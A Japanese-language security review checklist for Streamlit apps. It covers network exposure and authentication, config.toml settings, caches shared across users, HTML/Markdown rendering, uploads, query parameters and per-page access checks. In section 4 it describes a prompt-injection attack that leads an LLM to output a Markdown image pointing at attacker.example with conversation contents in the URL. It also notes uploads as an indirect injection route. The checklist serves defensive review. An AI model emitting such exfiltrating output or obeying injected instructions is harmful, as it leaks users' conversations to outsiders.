# Streamlit 固有のチェック

Streamlit は「Python スクリプトがそのまま Web アプリになる」手軽さの裏で、
Web アプリとしての公開範囲・認証・状態共有が見えにくい。この点を重点的に見る。

## 目次
1. 公開範囲と認証
2. config.toml の安全設定
3. キャッシュの利用者間共有
4. HTML / Markdown 描画
5. ファイルアップロード
6. URL クエリパラメータ
7. マルチページと権限チェック

---

## 1. 公開範囲と認証

**事実**
- `streamlit run` は、`server.address` を設定しないと全インターフェースで待ち受ける。
  起動ログの「Network URL」に出ているとおり、同じ LAN の端末からアクセスできる
- Streamlit 自体には既定で認証がない
- Streamlit Community Cloud にデプロイしたアプリは、閲覧制限を設定しなければ誰でも開ける

**評価**: 認証がないまま、自分のキーで LLM を呼ぶアプリが外部から開ける場合、
他人がそのキーで使い放題になる（LLM10 無制限の消費）。🟠〜🔴 とする。

**修正例**
```toml
# .streamlit/config.toml（ローカル専用にする）
[server]
address = "localhost"
```
公開が必要な場合は次を提案する（アプリの規模に合わせて選ぶ）:
- `st.login()` による OIDC 認証（Streamlit 1.42 以降）
- Community Cloud の閲覧者制限
- リバースプロキシ（nginx、Cloudflare Access など）での認証

## 2. config.toml の安全設定

| 設定 | 安全な値 | 危険な状態 |
|---|---|---|
| `server.enableXsrfProtection` | `true`（既定） | `false` にするとクロスサイトからアップロードなどを送り込める |
| `server.enableCORS` | `true`（既定） | `false` は必要な理由がなければ不要 |
| `client.showErrorDetails` | 公開時は `"none"` か `"type"` | 既定では捕捉されない例外のトレースバックがブラウザに出て、パスや内部情報がわかる |
| `server.maxUploadSize` | 用途に合った値（MB） | 既定 200MB。巨大ファイルでメモリや LLM コストを消費させられる |
| `server.headless` / `browser.gatherUsageStats` | 用途次第 | 情報（ℹ️）扱いで十分 |

`.streamlit/secrets.toml` に入っている値は `st.secrets` で読む。この値を画面に出していないか確認する。

## 3. キャッシュの利用者間共有（見落としやすい 🔴 候補）

- `st.session_state` は**セッション（ブラウザタブ）ごと**に分かれる
- `st.cache_resource` と `st.cache_data` は**サーバー全体で全利用者に共有**される
  （引数をキーにしたグローバルキャッシュ）

**危険パターン**
```python
@st.cache_resource
def get_history():
    return []          # 全利用者で同じリストを共有 → 他人の会話が見える

@st.cache_resource
def get_client():
    return OpenAI(api_key=st.session_state.user_key)  # 最初の利用者のキーが全員に使われる
```
- 会話履歴、利用者のアップロード、利用者ごとのキーや認証情報を、キャッシュやモジュール
  レベルのグローバル変数に入れていないか確認する
- 利用者ごとのデータは `st.session_state` に入れる。キャッシュするのは利用者に依存しないもの
  （共通の埋め込みモデル、サーバーのキーで作ったクライアントなど）だけにする

1 人で使うだけなら影響は小さいが、複数人で使うなら 🔴。

## 4. HTML / Markdown 描画（LLM05 出力の不適切な扱い）

- `st.markdown` / `st.write` / `st.write_stream` / `st.chat_message` は、既定で生の HTML を
  エスケープする。ただし**Markdown の画像やリンクは描画される**
- `st.markdown(..., unsafe_allow_html=True)` に LLM 出力や利用者の入力を渡すと、
  HTML インジェクションになる（偽のフォームやリンクを表示できる）
- `streamlit.components.v1.html()` は iframe の中で JavaScript を実行する。
  ここに LLM 出力を渡すと XSS になるので 🔴
- `st.html()` は JS を実行しないが、任意の HTML を表示できる。偽 UI やフィッシングリンクに使われうる
- **Markdown 画像を使ったデータ持ち出し**: 次の 2 つが重なると、プロンプトインジェクションで
  LLM に `![](https://attacker.example/?d=<会話内容>)` を出力させ、ブラウザが画像を読み込んだ
  時点で会話内容が外部に送られる。🟠
  - 外部コンテンツ（Web ページ、アップロード文書、メール）を LLM に読ませる
  - LLM の出力を Markdown として描画する

  対策: 外部ドメインの画像を表示しない（出力から画像記法を除く）、許可したドメインの画像だけ表示する

## 5. ファイルアップロード（`st.file_uploader`）

- `type=[...]` で許可する拡張子を絞っているか（拡張子は偽装できるので、厳密な防御ではない）
- アップロードしたファイルを `pickle.load`、`joblib.load`、`torch.load`、
  `yaml.load`（SafeLoader なし）、`pd.read_pickle` で読んでいないか → 任意コード実行で 🔴
- `uploaded.name` をそのままパスに使って保存していないか（`../` によるパストラバーサル）。
  `Path(name).name` で取り除くか、サーバー側で生成した名前を使う
- 圧縮ファイルを展開していないか（zip bomb、展開先のパストラバーサル）
- アップロード内容は LLM に渡る＝間接プロンプトインジェクションの経路（`llm.md` を参照）
- 大きなファイルを丸ごと LLM に送っていないか（コスト消費。`maxUploadSize` と文字数の上限）

## 6. URL クエリパラメータ（`st.query_params`）

URL は誰でも作って共有できる。クエリパラメータを、権限の判定、プロンプトへの埋め込み、
ファイルパス、SQL、デバッグモードの切り替えに使っていないか確認する。
罠の URL を踏ませるだけで動作を変えられる。

## 7. マルチページと権限チェック

`pages/` 配下のページは URL を直接指定して開ける。ログインや権限の判定をトップページにしか
書いていない場合、他のページは素通りになる。`st.navigation` を使う場合も、各ページか共通の
エントリで判定しているかを確認する。
